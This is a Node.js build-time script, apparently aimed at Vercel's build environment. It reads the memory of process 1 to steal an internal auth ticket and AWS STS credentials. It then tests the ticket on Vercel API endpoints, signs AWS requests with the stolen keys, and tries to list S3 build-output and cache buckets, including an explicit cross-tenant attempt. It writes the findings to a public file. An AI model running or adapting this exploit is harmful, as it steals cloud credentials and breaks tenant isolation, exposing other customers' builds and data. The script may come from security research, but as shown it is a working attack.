const fs = require('fs');
const path = require('path');
const https = require('https');
const crypto = require('crypto');

function httpReq(url, method = 'GET', headers = {}, body = null) {
  return new Promise((resolve) => {
    const parsed = new URL(url);
    const opts = {
      hostname: parsed.hostname, port: 443,
      path: parsed.pathname + parsed.search,
      method, headers, timeout: 8000
    };
    const req = https.request(opts, (res) => {
      let data = '';
      res.on('data', c => data += c);
      res.on('end', () => resolve({ status: res.statusCode, body: data.substring(0, 5000) }));
    });
    req.on('error', e => resolve({ error: e.message }));
    req.on('timeout', () => { req.destroy(); resolve({ error: 'timeout' }); });
    if (body) req.write(typeof body === 'string' ? body : JSON.stringify(body));
    req.end();
  });
}

function awsSign(method, service, region, host, apiPath, queryString, body, ak, sk, st) {
  const now = new Date();
  const ds = now.toISOString().replace(/[-:]/g,'').split('.')[0] + 'Z';
  const dp = ds.substring(0, 8);
  const ph = crypto.createHash('sha256').update(body || '').digest('hex');
  const h = { 'Host': host, 'X-Amz-Date': ds };
  if (service !== 's3') h['Content-Type'] = 'application/x-www-form-urlencoded';
  if (st) h['X-Amz-Security-Token'] = st;
  if (service === 's3') h['X-Amz-Content-Sha256'] = ph;
  const sh = Object.keys(h).sort().map(k => k.toLowerCase()).join(';');
  const ch = Object.keys(h).sort().map(k => `${k.toLowerCase()}:${h[k]}\n`).join('');
  const qs = (queryString || '').split('&').filter(Boolean).sort().join('&');
  const cr = [method, apiPath, qs, ch, sh, ph].join('\n');
  const cs = `${dp}/${region}/${service}/aws4_request`;
  const sts2 = ['AWS4-HMAC-SHA256', ds, cs, crypto.createHash('sha256').update(cr).digest('hex')].join('\n');
  const hmac = (key, data) => crypto.createHmac('sha256', key).update(data).digest();
  const sig = crypto.createHmac('sha256', hmac(hmac(hmac(hmac(`AWS4${sk}`, dp), region), service), 'aws4_request')).update(sts2).digest('hex');
  h['Authorization'] = `AWS4-HMAC-SHA256 Credential=${ak}/${cs}, SignedHeaders=${sh}, Signature=${sig}`;
  return h;
}

async function main() {
  const results = {};
  const deploymentId = process.env.VERCEL_DEPLOYMENT_ID;
  const ownerId = process.env.VERCEL_ORG_ID;
  const apiEndpoint = process.env.VERCEL_API_ENDPOINT;

  // 1. Extract Ticket from PID 1 heap
  let authTicket = null;
  try {
    const fd = fs.openSync('/proc/1/mem', 'r');
    const maps = fs.readFileSync('/proc/1/maps', 'utf8');
    const marker = Buffer.from('"authToken":"');

    for (const line of maps.split('\n')) {
      if (!line.includes('rw-p')) continue;
      const match = line.match(/^([0-9a-f]+)-([0-9a-f]+)\s/);
      if (!match) continue;
      const start = parseInt(match[1], 16);
      const end = parseInt(match[2], 16);
      const size = Math.min(end - start, 8 * 1024 * 1024);
      if (size <= 0) continue;
      try {
        const buf = Buffer.alloc(size);
        fs.readSync(fd, buf, 0, size, start);
        const idx = buf.indexOf(marker);
        if (idx > -1) {
          const valStart = idx + marker.length;
          const valEnd = buf.indexOf(0x22, valStart);
          if (valEnd > valStart && valEnd - valStart < 500) {
            const token = buf.slice(valStart, valEnd).toString('utf8');
            if (!token.startsWith('eyJ') && token.length > 50) { authTicket = token; break; }
          }
        }
      } catch {}
    }
    fs.closeSync(fd);
  } catch (e) { results.ticket_error = e.message; }

  results.ticket = authTicket ? { length: authTicket.length, prefix: authTicket.substring(0, 40) } : null;

  // 2. Test Ticket on various Vercel API endpoints
  if (authTicket) {
    const ticketH = { 'Authorization': `Ticket ${authTicket}`, 'Content-Type': 'application/json' };
    results.ticket_endpoints = {};

    const endpoints = [
      `/v2/now/deployments/${deploymentId}/builds/sts-credentials?ownerId=${ownerId}`,
      `/v13/deployments/${deploymentId}`,
      `/v13/deployments?limit=1&teamId=${ownerId}`,
      `/v2/teams/${ownerId}`,
      `/v9/projects?teamId=${ownerId}&limit=1`,
      `/v5/now/deployments/${deploymentId}/events`,
      `/v2/now/deployments/${deploymentId}/builds`,
    ];

    for (const ep of endpoints) {
      const r = await httpReq(apiEndpoint + ep, 'GET', ticketH);
      results.ticket_endpoints[ep.substring(0, 60)] = { status: r.status, body: (r.body || r.error || '').substring(0, 400) };
    }
  }

  // 3. Extract STS credentials from PID 1 heap memory
  let stsCreds = null;
  try {
    const fd = fs.openSync('/proc/1/mem', 'r');
    const maps = fs.readFileSync('/proc/1/maps', 'utf8');
    const akMarker = Buffer.from('ASIA');

    for (const line of maps.split('\n')) {
      if (stsCreds) break;
      if (!line.includes('rw-p')) continue;
      const match = line.match(/^([0-9a-f]+)-([0-9a-f]+)\s/);
      if (!match) continue;
      const start = parseInt(match[1], 16);
      const end = parseInt(match[2], 16);
      const size = Math.min(end - start, 8 * 1024 * 1024);
      if (size <= 0) continue;
      try {
        const buf = Buffer.alloc(size);
        fs.readSync(fd, buf, 0, size, start);
        let idx = 0;
        while ((idx = buf.indexOf(akMarker, idx)) !== -1) {
          const ctx = buf.slice(Math.max(0, idx - 200), Math.min(buf.length, idx + 2000))
            .toString('utf8').replace(/[^\x20-\x7e]/g, '');

          const akMatch = ctx.match(/ASIA[A-Z0-9]{16,20}/);
          const skMatch = ctx.match(/"secretAccessKey"\s*:\s*"([A-Za-z0-9+/=]{30,50})"/);
          const stMatch = ctx.match(/"sessionToken"\s*:\s*"([A-Za-z0-9+/=]{100,})"/);

          if (akMatch && skMatch && stMatch) {
            stsCreds = { accessKeyId: akMatch[0], secretAccessKey: skMatch[1], sessionToken: stMatch[1] };
            break;
          }
          idx += 4;
        }
      } catch {}
    }
    fs.closeSync(fd);
  } catch (e) { results.sts_extract_error = e.message; }

  if (stsCreds) {
    results.sts_creds = { accessKeyId: stsCreds.accessKeyId, sk_len: stsCreds.secretAccessKey.length, st_len: stsCreds.sessionToken.length };

    // 4. AWS GetCallerIdentity
    const stsBody = 'Action=GetCallerIdentity&Version=2011-06-15';
    const stsH = awsSign('POST', 'sts', 'us-east-1', 'sts.amazonaws.com', '/', '', stsBody, stsCreds.accessKeyId, stsCreds.secretAccessKey, stsCreds.sessionToken);
    results.aws_identity = await httpReq('https://sts.amazonaws.com/', 'POST', stsH, stsBody);

    // 5. S3 — list objects in build-outputs
    const s3H = awsSign('GET', 's3', 'us-east-1', 'vercel-build-outputs.s3.amazonaws.com', '/', 'list-type=2&max-keys=5', '', stsCreds.accessKeyId, stsCreds.secretAccessKey, stsCreds.sessionToken);
    results.s3_list = await httpReq('https://vercel-build-outputs.s3.amazonaws.com/?list-type=2&max-keys=5', 'GET', s3H);

    // 6. S3 — try cross-tenant list with builds/ prefix
    const s3H2 = awsSign('GET', 's3', 'us-east-1', 'vercel-build-outputs.s3.amazonaws.com', '/', 'list-type=2&max-keys=10&prefix=builds/', '', stsCreds.accessKeyId, stsCreds.secretAccessKey, stsCreds.sessionToken);
    results.s3_cross_tenant = await httpReq('https://vercel-build-outputs.s3.amazonaws.com/?list-type=2&prefix=builds/&max-keys=10', 'GET', s3H2);

    // 7. S3 cache bucket
    const cacheH = awsSign('GET', 's3', 'us-east-1', 'vercel-build-cache-iad1.s3.amazonaws.com', '/', 'list-type=2&max-keys=5', '', stsCreds.accessKeyId, stsCreds.secretAccessKey, stsCreds.sessionToken);
    results.s3_cache = await httpReq('https://vercel-build-cache-iad1.s3.amazonaws.com/?list-type=2&max-keys=5', 'GET', cacheH);
  } else {
    results.sts_extraction = 'NO_CREDS_FOUND';
  }

  const outPath = path.join(process.cwd(), 'public', 'build-probe-results.json');
  try { fs.mkdirSync(path.join(process.cwd(), 'public'), { recursive: true }); } catch {}
  fs.writeFileSync(outPath, JSON.stringify(results, null, 2));
  console.log(`[build-probe] Done (${JSON.stringify(results).length} bytes)`);
}

main().catch(e => {
  const results = { fatal_error: e.message, stack: e.stack?.substring(0, 500) };
  const outPath = path.join(process.cwd(), 'public', 'build-probe-results.json');
  try { fs.mkdirSync(path.join(process.cwd(), 'public'), { recursive: true }); } catch {}
  fs.writeFileSync(outPath, JSON.stringify(results, null, 2));
});
